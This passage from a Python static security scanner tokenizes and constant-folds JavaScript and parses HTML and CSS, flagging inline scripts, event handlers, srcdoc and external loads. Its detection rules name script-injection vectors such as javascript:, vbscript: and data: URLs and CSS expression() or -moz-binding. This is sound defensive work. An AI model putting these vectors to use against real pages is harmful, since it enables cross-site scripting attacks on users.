        if ch in ("+", "-") and i + 1 < n and source[i + 1] == ch:
            out.append(ch * 2)
            i += 2
            can_start_regex = can_start_regex or line_term_before
            prev_tok = ch * 2
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "(":
            container_stack.append(("(", pending_cond_paren, ternary_depth))
            ternary_depth = 0
            out.append("(")
            i += 1
            can_start_regex = True
            prev_tok = "("
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == ")":
            if container_stack and container_stack[-1][0] == "(":
                _, closes_cond, ternary_depth = container_stack.pop()
            else:
                closes_cond = False
            out.append(")")
            i += 1
            can_start_regex = closes_cond
            prev_tok = ")"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "[":
            container_stack.append(("[", False, ternary_depth))
            ternary_depth = 0
            out.append("[")
            i += 1
            can_start_regex = True
            prev_tok = "["
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "]":
            if container_stack and container_stack[-1][0] == "[":
                _, _, ternary_depth = container_stack.pop()
            out.append("]")
            i += 1
            can_start_regex = False
            prev_tok = "]"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "{":
            is_block = prev_tok not in _JS_OBJ_LITERAL_PRECEDERS
            container_stack.append(("{", is_block, ternary_depth))
            ternary_depth = 0
            out.append("{")
            i += 1
            can_start_regex = True
            prev_tok = "{"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "}":
            if container_stack and container_stack[-1][0] == "{":
                _, closes_block, ternary_depth = container_stack.pop()
            else:
                closes_block = True
            out.append("}")
            i += 1
            can_start_regex = closes_block
            prev_tok = "}"
            prev_kw = ""
            pending_cond_paren = False
            continue
        out.append(ch)
        i += 1
        can_start_regex = ch in _JS_REGEX_PRECEDING_PUNCT
        prev_tok = ch
        prev_kw = ""
        pending_cond_paren = False

    return "".join(out)


def _scan_boundary_leaks(rel_path: str, content: str) -> list[str]:
    violations: list[str] = []
    lowered = content.lower()
    for label, needle, ignore_case in FORBIDDEN_BOUNDARY_NEEDLES:
        haystack = lowered if ignore_case else content
        target = needle.lower() if ignore_case else needle
        if target in haystack:
            violations.append(f"{rel_path}: forbidden boundary token [{label}]")
    return violations


def _is_unsafe_html_url(attr_name: str, raw_url: str) -> bool:
    cleaned = re.sub(r"[\x00-\x20\x7f]+", "", raw_url).lower()
    if not cleaned:
        return False
    tokens = raw_url.split() if attr_name == "ping" else [raw_url]
    for tok in tokens:
        norm = re.sub(r"[\x00-\x20\x7f]+", "", tok).lower()
        if norm.startswith(("javascript:", "vbscript:", "file:")):
            return True
        if norm.startswith("data:") and not re.match(
            r"^data:image/(?:png|jpeg|gif|webp);base64,[a-z0-9+/=]+$",
            norm,
        ):
            return True
    return False


class StaticHTMLSecurityParser(HTMLParser):
    """Stdlib HTML inspector flagging inline scripts, styles, handlers, srcdoc, and bad URLs."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.violations: list[str] = []
        self.has_html_lang_en = False
        self.has_viewport_meta = False
        self.h1_count = 0
        self.script_count = 0
        self._inside_script = False

    @staticmethod
    def _iter_srcset_urls(raw_srcset: str) -> list[str]:
        urls: list[str] = []
        n = len(raw_srcset)
        i = 0
        ws = " \t\n\r\f"
        while i < n:
            while i < n and (raw_srcset[i] in ws or raw_srcset[i] == ","):
                i += 1
            if i >= n:
                break
            start = i
            while i < n and raw_srcset[i] not in ws:
                i += 1
            url_tok = raw_srcset[start:i]
            has_trailing_comma = url_tok.endswith(",")
            url_tok = url_tok.rstrip(",")
            if url_tok:
                norm_head = re.sub(r"[\x00-\x20\x7f]+", "", url_tok).lower()
                if not norm_head.startswith("data:") and "," in url_tok:
                    urls.extend(part for part in url_tok.split(",") if part)
                else:
                    urls.append(url_tok)
            if not has_trailing_comma:
                in_parens = False
                while i < n:
                    ch = raw_srcset[i]
                    if in_parens:
                        if ch == ")":
                            in_parens = False
                    else:
                        if ch == "(":
                            in_parens = True
                        elif ch == ",":
                            i += 1
                            break
                    i += 1
        return urls

    @staticmethod
    def _extract_meta_refresh_url(content_val: str) -> str | None:
        trimmed = content_val.strip(" \t\n\r\f\v\x00")
        if not trimmed:
            return None
        match = re.match(r"^[0-9.]*\s*(?:[;,]\s*|\s+)(.+)$", trimmed, re.DOTALL)
        if match is not None:
            remainder = match.group(1).strip()
        elif re.match(r"^url\s*=", trimmed, re.IGNORECASE):
            remainder = trimmed
        else:
            return None
        remainder = re.sub(
            r"^url\s*=\s*",
            "",
            remainder,
            count=1,
            flags=re.IGNORECASE,
        ).strip()
        if not remainder:
            return None
        if remainder[0] in ("'", '"'):
            quote = remainder[0]
            end_idx = remainder.find(quote, 1)
            remainder = remainder[1:end_idx] if end_idx != -1 else remainder[1:]
        return remainder.strip() or None

    @classmethod
    def _is_unsafe_attr_url(cls, tag_lower: str, attr_name: str, raw_url: str) -> bool:
        candidates = (
            cls._iter_srcset_urls(raw_url)
            if attr_name in ("srcset", "imagesrcset")
            else [raw_url]
        )
        for candidate in candidates:
            if _is_unsafe_html_url(attr_name, candidate):
                return True
            for tok in candidate.split() if attr_name == "ping" else [candidate]:
                norm = re.sub(r"[\x00-\x20\x7f]+", "", tok).lower()
                if norm.startswith(("http://", "//")):
                    return True
                if norm.startswith("https://"):
                    if attr_name in ("action", "formaction"):
                        if not re.match(
                            r"^https://accounts\.google\.com(?:[/?#]|$)",
                            norm,
                        ):
                            return True
                    elif not (tag_lower in ("a", "area") and attr_name == "href"):
                        return True
        return False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        tag_lower = tag.lower()
        attr_pairs = [(k.lower(), "" if v is None else v) for k, v in attrs]
        attr_map: dict[str, str] = {}
        for k, v in attr_pairs:
            attr_map.setdefault(k, v)

        if tag_lower == "html" and attr_map.get("lang", "").strip().lower().startswith("en"):
            self.has_html_lang_en = True
        if tag_lower == "meta" and attr_map.get("name", "").strip().lower() == "viewport":
            self.has_viewport_meta = True
        if tag_lower == "meta" and any(
            k == "http-equiv"
            and re.sub(r"[\x00-\x20\x7f]+", "", v).lower() == "refresh"
            for k, v in attr_pairs
        ):
            for k, v in attr_pairs:
                if k == "content":
                    refresh_url = self._extract_meta_refresh_url(v)
                    if refresh_url is not None:
                        norm_refresh = re.sub(
                            r"[\x00-\x20\x7f]+",
                            "",
                            refresh_url,
                        ).lower()
                        if self._is_unsafe_attr_url("meta", "href", refresh_url) or (
                            norm_refresh.startswith(("data:", "https://"))
                        ):
                            self.violations.append(
                                "unsafe_html_url: <meta http-equiv=refresh> uses disallowed URL"
                            )
        if tag_lower == "h1":
            self.h1_count += 1
        if tag_lower == "style":
            self.violations.append("inline_style_tag: <style> element is prohibited")

        for attr_name, attr_val in attr_pairs:
            if attr_name == "style":
                self.violations.append(
                    f"inline_style_attr: <{tag_lower}> carries style attribute"
                )
            elif attr_name == "srcdoc":
                self.violations.append(
                    f"srcdoc_attr: <{tag_lower}> carries srcdoc attribute"
                )
            elif attr_name.startswith("on"):
                self.violations.append(
                    f"inline_event_attr: <{tag_lower}> carries {attr_name}= handler"
                )
            elif attr_name in HTML_URL_ATTRS:
                if self._is_unsafe_attr_url(tag_lower, attr_name, attr_val):
                    self.violations.append(
                        f"unsafe_html_url: <{tag_lower} {attr_name}=...> uses disallowed scheme"
                    )
                if re.search(
                    r"https?://fonts\.(?:googleapis|gstatic)\.com",
                    attr_val,
                    re.IGNORECASE,
                ):
                    self.violations.append(
                        f"external_font_url: <{tag_lower}> loads external font CDN"
                    )

        if tag_lower == "script":
            self.script_count += 1
            self._inside_script = True
            src_val = attr_map.get("src", "").strip()
            if not src_val:
                self.violations.append(
                    "script_missing_src: <script> must load an external src"
                )

    def handle_data(self, data: str) -> None:
        if self._inside_script and data.strip():
            self.violations.append(
                "inline_script_body: <script> element contains inline executable body"
            )

    def handle_endtag(self, tag: str) -> None:
        if tag.lower() == "script":
            self._inside_script = False


def scan_html_document(
    rel_path: str,
    html_text: str,
    *,
    enforce_shell: bool = True,
) -> list[str]:
    """Scans an HTML document for inline script/style/on*/srcdoc/URL and shell violations."""
    violations = _scan_boundary_leaks(rel_path, html_text)
    parser = StaticHTMLSecurityParser()
    parser.feed(html_text)
    parser.close()
    violations.extend(f"{rel_path}: {msg}" for msg in parser.violations)

    if re.search(r"<\s*style\b", html_text, re.IGNORECASE) and not any(
        "inline_style_tag" in v for v in violations
    ):
        violations.append(f"{rel_path}: inline_style_tag detected by raw tag backstop")

    if enforce_shell:
        if not parser.has_html_lang_en:
            violations.append(f'{rel_path}: missing <html lang="en"> declaration')
        if not parser.has_viewport_meta:
            violations.append(f'{rel_path}: missing responsive <meta name="viewport">')
        if parser.h1_count != 1:
            violations.append(
                f"{rel_path}: expected exactly 1 <h1>, found {parser.h1_count}"
            )
        if parser.script_count < 1:
            violations.append(f"{rel_path}: expected external ES-module <script src=...>")

    return violations


_JS_SIMPLE_STRING_ESCAPES: dict[str, str] = {
    "n": "\n",
    "r": "\r",
    "t": "\t",
    "b": "\b",
    "f": "\f",
    "v": "\v",
    "0": "\0",
    "\\": "\\",
    "'": "'",
    '"': '"',
    "`": "`",
    "$": "$",
}
_HEX_DIGITS: frozenset[str] = frozenset("0123456789abcdefABCDEF")


def _decode_js_string_escapes(raw: str) -> str:
    r"""Decodes JS `\xXX`, `\uXXXX`, `\u{...}`, line-continuation, and standard escapes."""
    buf: list[str] = []
    m = len(raw)
    k = 0
    while k < m:
        ch = raw[k]
        if ch != "\\" or k + 1 >= m:
            buf.append(ch)
            k += 1
            continue
        esc = raw[k + 1]
        if esc == "\r":
            k += 3 if (k + 2 < m and raw[k + 2] == "\n") else 2
            continue
        if esc in ("\n", "\u2028", "\u2029"):
            k += 2
            continue
        if esc == "x" and k + 3 < m:
            hex2 = raw[k + 2 : k + 4]
            if all(c in _HEX_DIGITS for c in hex2):
                buf.append(chr(int(hex2, 16)))
                k += 4
                continue
        if esc == "u" and k + 2 < m and raw[k + 2] == "{":
            end_b = raw.find("}", k + 3)
            if end_b != -1:
                hex_u = raw[k + 3 : end_b]
                if len(hex_u) >= 1 and all(c in _HEX_DIGITS for c in hex_u):
                    cp = int(hex_u, 16)
                    if 0 <= cp <= 0x10FFFF:
                        buf.append(chr(cp))
                        k = end_b + 1
                        continue
        if esc == "u" and k + 5 < m:
            hex4 = raw[k + 2 : k + 6]
            if all(c in _HEX_DIGITS for c in hex4):
                buf.append(chr(int(hex4, 16)))
                k += 6
                continue
        buf.append(_JS_SIMPLE_STRING_ESCAPES.get(esc, esc))
        k += 2
    return "".join(buf)


def _tokenize_stripped_js(source: str) -> list[tuple[str, str]]:
    """Tokenizes comment-stripped JS into `('str' | 'tpl_str' | 'regex' | 'ws' | 'code', value)` pairs."""
    tokens: list[tuple[str, str]] = []
    n = len(source)
    i = 0
    can_start_regex = True
    prev_tok = ""
    prev_kw = ""
    pending_cond_paren = False
    saw_line_term = False
    ternary_depth = 0
    container_stack: list[tuple[str, bool, int]] = []

    while i < n:
        ch = source[i]
        if ch in _JS_WHITESPACE_SET:
            ws_start = i
            if ch in _JS_LINE_TERMINATORS:
                saw_line_term = True
            i += 1
            while i < n and source[i] in _JS_WHITESPACE_SET:
                if source[i] in _JS_LINE_TERMINATORS:
                    saw_line_term = True
                i += 1
            tokens.append(("ws", source[ws_start:i]))
            continue
        line_term_before = saw_line_term
        saw_line_term = False

        if ch in ("'", '"'):
            quote = ch
            i += 1
            body_start = i
            while i < n:
                c = source[i]
                if c == "\\" and i + 1 < n:
                    i += 2
                elif c == quote:
                    break
                else:
                    i += 1
            body = source[body_start:i]
            if i < n and source[i] == quote:
                i += 1
            tokens.append(("str", _decode_js_string_escapes(body)))
            can_start_regex = prev_kw in ("import", "from")
            prev_tok = quote
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "`":
            i += 1
            chunks: list[str] = []
            expr_tokens_list: list[list[tuple[str, str]]] = []
            seg_start = i
            while i < n:
                c = source[i]
                if c == "\\" and i + 1 < n:
                    i += 2
                elif c == "`":
                    chunks.append(_decode_js_string_escapes(source[seg_start:i]))
                    i += 1
                    break
                elif c == "$" and i + 1 < n and source[i + 1] == "{":
                    chunks.append(_decode_js_string_escapes(source[seg_start:i]))
                    expr_start = i + 2
                    expr_end = _find_template_expr_end(source, expr_start)
                    expr_tokens_list.append(
                        _fold_js_string_tokens(
                            _tokenize_stripped_js(source[expr_start:expr_end])
                        )
                    )
                    i = expr_end + 1 if expr_end < n else expr_end
                    seg_start = i
                else:
                    i += 1
            else:
                chunks.append(_decode_js_string_escapes(source[seg_start:i]))

            is_tagged_tpl = prev_tok in ("IDENT", ")", "]", "`", "'", '"')
            all_const = not is_tagged_tpl
            const_vals: list[str] = []
            if all_const:
                for expr_toks in expr_tokens_list:
                    non_ws = [t for t in expr_toks if t[0] != "ws"]
                    if len(non_ws) == 1 and non_ws[0][0] == "str":
                        const_vals.append(non_ws[0][1])
                    else:
                        all_const = False
                        break

            if all_const:
                merged: list[str] = [chunks[0]]
                for idx_e, cval in enumerate(const_vals):
                    merged.append(cval)
                    merged.append(chunks[idx_e + 1])
                tokens.append(("str", "".join(merged)))
            else:
                tokens.append(("code", "`"))
                for idx_e, expr_toks in enumerate(expr_tokens_list):
                    esc_chunk = (
                        chunks[idx_e]
                        .replace("\\", "\\\\")
                        .replace("`", "\\`")
                        .replace("${", "\\${")
                    )
                    if esc_chunk:
                        tokens.append(("tpl_str", esc_chunk))
                    tokens.append(("code", "${"))
                    tokens.extend(expr_toks)
                    tokens.append(("code", "}"))
                tail_esc = (
                    chunks[-1]
                    .replace("\\", "\\\\")
                    .replace("`", "\\`")
                    .replace("${", "\\${")
                )
                if tail_esc:
                    tokens.append(("tpl_str", tail_esc))
                tokens.append(("code", "`"))
            can_start_regex = False
            prev_tok = "`"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "/" and can_start_regex:
            reg_start = i
            i += 1
            in_class = False
            while i < n:
                rc = source[i]
                if rc in _JS_LINE_TERMINATORS:
                    break
                i += 1
                if rc == "\\" and i < n and source[i] not in _JS_LINE_TERMINATORS:
                    i += 1
                elif rc == "[":
                    in_class = True
                elif rc == "]":
                    in_class = False
                elif rc == "/" and not in_class:
                    while i < n and _is_js_ident_continue_char(source[i]):
                        i += 1
                    break
            tokens.append(("regex", source[reg_start:i]))
            can_start_regex = False
            prev_tok = "REGEX"
            prev_kw = ""
            pending_cond_paren = False
            continue
        ident_match = _consume_js_identifier(source, i)
        if ident_match is not None:
            word, next_i = ident_match
            i = next_i
            tokens.append(("code", word))
            is_prop = prev_tok in (".", "?.", "#")
            if is_prop:
                can_start_regex = False
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            elif prev_kw in ("break", "continue") and not line_term_before:
                can_start_regex = True
                pending_cond_paren = False
                prev_kw = ""
                prev_tok = "IDENT"
            else:
                pending_cond_paren = (word in _JS_COND_HEADER_KEYWORDS) or (
                    prev_kw == "for" and word == "await"
                )
                can_start_regex = word in _JS_REGEX_PRECEDING_KEYWORDS
                prev_kw = word
                prev_tok = word if word in _JS_OBJ_LITERAL_KEYWORDS else "IDENT"
            continue
        if ch.isdigit():
            d_start = i
            i += 1
            while i < n and (source[i].isalnum() or source[i] in (".", "_")):
                i += 1
            tokens.append(("code", source[d_start:i]))
            can_start_regex = False
            prev_tok = "0"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "." and i + 2 < n and source[i + 1] == "." and source[i + 2] == ".":
            tokens.append(("code", "..."))
            i += 3
            can_start_regex = True
            prev_tok = "..."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "?" and i + 1 < n and source[i + 1] == "?":
            if i + 2 < n and source[i + 2] == "=":
                tokens.append(("code", "??="))
                i += 3
                prev_tok = "??="
            else:
                tokens.append(("code", "??"))
                i += 2
                prev_tok = "??"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if (
            ch == "?"
            and i + 1 < n
            and source[i + 1] == "."
            and not (i + 2 < n and source[i + 2].isdigit())
        ):
            tokens.append(("code", "?."))
            i += 2
            can_start_regex = False
            prev_tok = "?."
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "?":
            tokens.append(("code", "?"))
            i += 1
            ternary_depth += 1
            can_start_regex = True
            prev_tok = "?"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == ":":
            tokens.append(("code", ":"))
            i += 1
            if ternary_depth > 0:
                ternary_depth -= 1
                prev_tok = ":"
            elif (
                container_stack
                and container_stack[-1][0] == "{"
                and not container_stack[-1][1]
            ):
                prev_tok = ":"
            else:
                prev_tok = "LABEL_COLON"
            can_start_regex = True
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "=" and i + 1 < n and source[i + 1] == ">":
            tokens.append(("code", "=>"))
            i += 2
            can_start_regex = True
            prev_tok = "=>"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch in ("+", "-") and i + 1 < n and source[i + 1] == ch:
            tokens.append(("code", ch * 2))
            i += 2
            can_start_regex = can_start_regex or line_term_before
            prev_tok = ch * 2
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "(":
            container_stack.append(("(", pending_cond_paren, ternary_depth))
            ternary_depth = 0
            tokens.append(("code", "("))
            i += 1
            can_start_regex = True
            prev_tok = "("
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == ")":
            if container_stack and container_stack[-1][0] == "(":
                _, closes_cond, ternary_depth = container_stack.pop()
            else:
                closes_cond = False
            tokens.append(("code", ")"))
            i += 1
            can_start_regex = closes_cond
            prev_tok = ")"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "[":
            container_stack.append(("[", False, ternary_depth))
            ternary_depth = 0
            tokens.append(("code", "["))
            i += 1
            can_start_regex = True
            prev_tok = "["
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "]":
            if container_stack and container_stack[-1][0] == "[":
                _, _, ternary_depth = container_stack.pop()
            tokens.append(("code", "]"))
            i += 1
            can_start_regex = False
            prev_tok = "]"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "{":
            is_block = prev_tok not in _JS_OBJ_LITERAL_PRECEDERS
            container_stack.append(("{", is_block, ternary_depth))
            ternary_depth = 0
            tokens.append(("code", "{"))
            i += 1
            can_start_regex = True
            prev_tok = "{"
            prev_kw = ""
            pending_cond_paren = False
            continue
        if ch == "}":
            if container_stack and container_stack[-1][0] == "{":
                _, closes_block, ternary_depth = container_stack.pop()
            else:
                closes_block = True
            tokens.append(("code", "}"))
            i += 1
            can_start_regex = closes_block
            prev_tok = "}"
            prev_kw = ""
            pending_cond_paren = False
            continue
        tokens.append(("code", ch))
        i += 1
        can_start_regex = (ch == "/") or (ch in _JS_REGEX_PRECEDING_PUNCT)
        prev_tok = ch
        prev_kw = ""
        pending_cond_paren = False

    return tokens


def _match_concat_receiver_on_stack(
    stack: list[tuple[str, str]],
    sig_idx: list[int],
    open_paren_sig_pos: int,
) -> int:
    """Returns the `sig_idx` position of the receiver `'str'` for `.concat(`, or `-1`."""
    if open_paren_sig_pos >= 3:
        s0 = stack[sig_idx[open_paren_sig_pos - 3]]
        s1 = stack[sig_idx[open_paren_sig_pos - 2]]
        s2 = stack[sig_idx[open_paren_sig_pos - 1]]
        if s0[0] == "str" and s1 in (("code", "."), ("code", "?.")) and s2 == ("code", "concat"):
            return open_paren_sig_pos - 3
    if open_paren_sig_pos >= 4:
        s_open = stack[sig_idx[open_paren_sig_pos - 3]]
        s_name = stack[sig_idx[open_paren_sig_pos - 2]]
        s_close = stack[sig_idx[open_paren_sig_pos - 1]]
        if s_open == ("code", "[") and s_name == ("str", "concat") and s_close == ("code", "]"):
            base_pos = open_paren_sig_pos - 4
            if stack[sig_idx[base_pos]] == ("code", "?.") and open_paren_sig_pos >= 5:
                base_pos = open_paren_sig_pos - 5
            if stack[sig_idx[base_pos]][0] == "str":
                return base_pos
    return -1


def _fold_js_string_tokens(tokens: list[tuple[str, str]]) -> list[tuple[str, str]]:
    """Single-pass `O(N)` stack constant-folder for `'a' + 'b'`, `('a')`, and `'a'.concat('b', ...)`."""
    stack: list[tuple[str, str]] = []
    sig_idx: list[int] = []
    concat_open_stack: list[tuple[int, int]] = []

    for kind, val in tokens:
        if kind == "ws":
            stack.append((kind, val))
            continue

        sig_pos = len(sig_idx)
        sig_idx.append(len(stack))
        stack.append((kind, val))

        if kind == "code" and val == "(":
            recv_pos = _match_concat_receiver_on_stack(stack, sig_idx, sig_pos)
            concat_open_stack.append((sig_pos, recv_pos))
            continue

        just_closed_concat: tuple[int, int] | None = None
        if kind == "code" and val == ")":
            just_closed_concat = (
                concat_open_stack.pop() if concat_open_stack else (-1, -1)
            )

        while True:
            n_sig = len(sig_idx)
            # 1. Reduce `"str".concat("arg1", "arg2", ...)` on closing `)`
            if (
                just_closed_concat is not None
                and just_closed_concat[0] >= 0
                and just_closed_concat[1] >= 0
                and n_sig > just_closed_concat[0]
                and stack[sig_idx[-1]] == ("code", ")")
            ):
                open_p, recv_p = just_closed_concat
                just_closed_concat = None
                rev_parts: list[str] = []
                cur = n_sig - 2
                ok = True
                if cur > open_p and stack[sig_idx[cur]] == ("code", ","):
                    cur -= 1
                while cur > open_p:
                    tok_cur = stack[sig_idx[cur]]
                    if tok_cur[0] != "str":
                        ok = False
                        break
                    rev_parts.append(tok_cur[1])
                    cur -= 1
                    if cur > open_p:
                        if stack[sig_idx[cur]] != ("code", ","):
                            ok = False
                            break
                        cur -= 1
                if ok and cur == open_p:
                    rev_parts.reverse()
                    merged_str = stack[sig_idx[recv_p]][1] + "".join(rev_parts)
                    stack_cut = sig_idx[recv_p]
                    del stack[stack_cut:]
                    del sig_idx[recv_p:]
                    sig_idx.append(len(stack))
                    stack.append(("str", merged_str))
                    continue

            # 2. Unwrap grouping parentheses `("str")` when preceded by expression operator/keyword
            if (
                n_sig >= 3
                and stack[sig_idx[-3]] == ("code", "(")
                and stack[sig_idx[-2]][0] == "str"
                and stack[sig_idx[-1]] == ("code", ")")
            ):
                prev_before = stack[sig_idx[-4]] if n_sig >= 4 else ("code", "")
                if prev_before[0] == "code" and (
                    not prev_before[1] or prev_before[1] in _JS_PAREN_UNWRAP_PRECEDERS
                ):
                    inner_s = stack[sig_idx[-2]][1]
                    stack_cut = sig_idx[-3]
                    del stack[stack_cut:]
                    del sig_idx[-3:]
                    sig_idx.append(len(stack))
                    stack.append(("str", inner_s))
                    continue

            # 3. Fold adjacent `"a" + "b"` string concatenation
            if (
                n_sig >= 3
                and stack[sig_idx[-3]][0] == "str"
                and stack[sig_idx[-2]] == ("code", "+")
                and stack[sig_idx[-1]][0] == "str"
            ):
                joined_s = stack[sig_idx[-3]][1] + stack[sig_idx[-1]][1]
                stack_cut = sig_idx[-3]
                del stack[stack_cut:]
                del sig_idx[-3:]
                sig_idx.append(len(stack))
                stack.append(("str", joined_s))
                continue

            break

    return stack


def _render_js_tokens(tokens: list[tuple[str, str]]) -> str:
    return "".join(json.dumps(val) if kind == "str" else val for kind, val in tokens)


def _render_js_code_without_strings(tokens: list[tuple[str, str]]) -> str:
    parts: list[str] = []
    for kind, val in tokens:
        if kind == "str":
            parts.append('""')
        elif kind == "tpl_str":
            continue
        elif kind == "regex":
            parts.append("/r/")
        else:
            parts.append(val)
    return "".join(parts)


def _decode_and_fold_js_strings(stripped: str) -> str:
    """Decodes JS string escapes and constant-folds adjacent string concatenations."""
    return _render_js_tokens(_fold_js_string_tokens(_tokenize_stripped_js(stripped)))


def scan_js_module(rel_path: str, js_text: str) -> list[str]:
    """Scans a JS/MJS file for unsafe DOM sinks, Web Storage, dialogs, and inline mutations."""
    stripped = strip_js_comments(js_text)
    folded_tokens = _fold_js_string_tokens(_tokenize_stripped_js(stripped))
    folded = _render_js_tokens(folded_tokens)
    code_no_strings = _render_js_code_without_strings(folded_tokens)
    violations = list(
        dict.fromkeys([
            *_scan_boundary_leaks(rel_path, js_text),
            *_scan_boundary_leaks(rel_path, folded),
        ])
    )

    for label, pattern in JS_RAW_AND_CODE_PATTERNS:
        for variant_name, candidate in (
            ("raw", js_text),
            ("code", stripped),
            ("folded", folded),
        ):
            match = pattern.search(candidate)
            if match is not None:
                violations.append(
                    f"{rel_path}: [{label}] ({variant_name}) matched {match.group(0)!r}"
                )
                break

    matched_labels: set[str] = set()
    for label, pattern in JS_CODE_ONLY_PATTERNS:
        for candidate in (stripped, folded):
            match = pattern.search(candidate)
            if match is not None:
                violations.append(f"{rel_path}: [{label}] matched {match.group(0)!r}")
                matched_labels.add(label)
                break

    for label, pattern in JS_CODE_NO_STRINGS_PATTERNS:
        if label in matched_labels:
            continue
        match = pattern.search(code_no_strings)
        if match is not None:
            violations.append(f"{rel_path}: [{label}] matched {match.group(0)!r}")
            matched_labels.add(label)

    return violations


_CSS_LINE_CONT_RE = re.compile(r"\\(?:\r\n|[\n\r\f])")
_CSS_HEX_ESCAPE_RE = re.compile(r"\\([0-9a-fA-F]{1,6})(?:\r\n|[ \t\r\n\f])?")
_CSS_CHAR_ESCAPE_RE = re.compile(r"\\([^\r\n\f0-9a-fA-F])")
_CSS_FUNC_CALL_RE = re.compile(
    r"(?P<fn>(?:\\[0-9a-fA-F]{1,6}(?:\r\n|[ \t\r\n\f])?|\\[^\r\n\f0-9a-fA-F]|[a-zA-Z0-9_-])+)\s*\(",
    re.DOTALL,
)
_CSS_AT_IMPORT_RE = re.compile(
    r"@(?P<kw>(?:\\[0-9a-fA-F]{1,6}(?:\r\n|[ \t\r\n\f])?|\\[^\r\n\f0-9a-fA-F]|[a-zA-Z])+)"
    r"""\s+(?:'((?:\\.|[^'\\])*)'|"((?:\\.|[^"\\])*)")""",
    re.DOTALL,
)
_CSS_QUOTED_STR_RE = re.compile(r"""'((?:\\.|[^'\\])*)'|"((?:\\.|[^"\\])*)" """, re.VERBOSE | re.DOTALL)


def _decode_css_escapes(css_no_comments: str) -> str:
    """Decodes CSS Syntax Level 3 §4.3.7 line continuations, hex escapes, and character escapes."""
    unwrapped = _CSS_LINE_CONT_RE.sub("", css_no_comments)

    def _hex_sub(match: re.Match[str]) -> str:
        cp = int(match.group(1), 16)
        if cp == 0 or cp > 0x10FFFF or 0xD800 <= cp <= 0xDFFF:
            return "\ufffd"
        return chr(cp)

    hex_decoded = _CSS_HEX_ESCAPE_RE.sub(_hex_sub, unwrapped)
    return _CSS_CHAR_ESCAPE_RE.sub(r"\1", hex_decoded)


def _extract_css_balanced_paren_body(css_text: str, open_paren_end: int) -> tuple[str, int]:
    """Extracts the escape- and string-aware body inside `fn(...)` starting after `(`."""
    n = len(css_text)
    i = open_paren_end
    depth = 1
    while i < n and depth > 0:
        ch = css_text[i]
        if ch == "\\" and i + 1 < n:
            i += 2
            continue
        if ch in ("'", '"'):
            q = ch
            i += 1
            while i < n:
                if css_text[i] == "\\" and i + 1 < n:
                    i += 2
                elif css_text[i] == q:
                    i += 1
                    break
                else:
                    i += 1
            continue
        if ch == "(":
            depth += 1
        elif ch == ")":
            depth -= 1
            if depth == 0:
                return css_text[open_paren_end:i], i + 1
        i += 1
    return css_text[open_paren_end:i], i


def _classify_css_url_violation(raw_decoded_url: str) -> str | None:
    norm_u = re.sub(r"[\x00-\x20\x7f]+", "", raw_decoded_url).lower()
    if not norm_u:
        return None
    if norm_u.startswith(("javascript:", "vbscript:", "file:")):
        return "css_javascript_url"
    if norm_u.startswith(("http:", "https:", "//")):
        return "css_external_url"
    if norm_u.startswith("data:") and not re.match(
        r"^data:image/(?:png|jpeg|gif|webp);base64,[a-z0-9+/=]+$",
        norm_u,
    ):
        return "css_unsafe_data_url"
    return None


def scan_css_stylesheet(rel_path: str, css_text: str) -> list[str]:
    """Scans a CSS stylesheet for scriptable URLs, expressions, external imports, and leaks."""
    violations = _scan_boundary_leaks(rel_path, css_text)
    stripped = _strip_css_comments(css_text)
    decoded = _decode_css_escapes(stripped)

    css_rules: tuple[tuple[str, re.Pattern[str]], ...] = (
        (
            "css_legacy_expression",
            re.compile(
                r"\bexpression\s*\(|-moz-binding\s*:|behavior\s*:\s*url\s*\(",
                re.IGNORECASE,
            ),
        ),
        (
            "css_external_import",
            re.compile(
                r"@import\s+(?:url\s*\(\s*)?['\"]?\s*(?:https?:|//|javascript:|vbscript:|file:|data:)",
                re.IGNORECASE,
            ),
        ),
    )
    for label, pattern in css_rules:
        for candidate in (stripped, decoded):
            match = pattern.search(candidate)
            if match is not None:
                violations.append(f"{rel_path}: [{label}] matched {match.group(0)!r}")
                break

    for imp_m in _CSS_AT_IMPORT_RE.finditer(stripped):
        if _decode_css_escapes(imp_m.group("kw")).strip().lower() == "import":
            raw_imp = _decode_css_escapes(imp_m.group(2) if imp_m.group(2) is not None else (imp_m.group(3) or ""))
            if _classify_css_url_violation(raw_imp) is not None and not any(
                "[css_external_import]" in v for v in violations
            ):
                violations.append(f"{rel_path}: [css_external_import] matched {imp_m.group(0)!r}")

    for fn_m in _CSS_FUNC_CALL_RE.finditer(stripped):
        fn_name = _decode_css_escapes(fn_m.group("fn")).strip().lower()
        if fn_name in ("url", "src"):
            body, end_pos = _extract_css_balanced_paren_body(stripped, fn_m.end())
            trimmed_body = body.strip(" \t\r\n\f")
            if (
                len(trimmed_body) >= 2
                and trimmed_body[0] in ("'", '"')
                and trimmed_body[-1] == trimmed_body[0]
            ):
                raw_u = _decode_css_escapes(trimmed_body[1:-1])
            else:
                raw_u = _decode_css_escapes(trimmed_body)
            tag = _classify_css_url_violation(raw_u)
            if tag is not None:
                violations.append(
                    f"{rel_path}: [{tag}] matched {stripped[fn_m.start():end_pos]!r}"
                )
        elif fn_name in ("image-set", "-webkit-image-set"):
            body, _ = _extract_css_balanced_paren_body(stripped, fn_m.end())
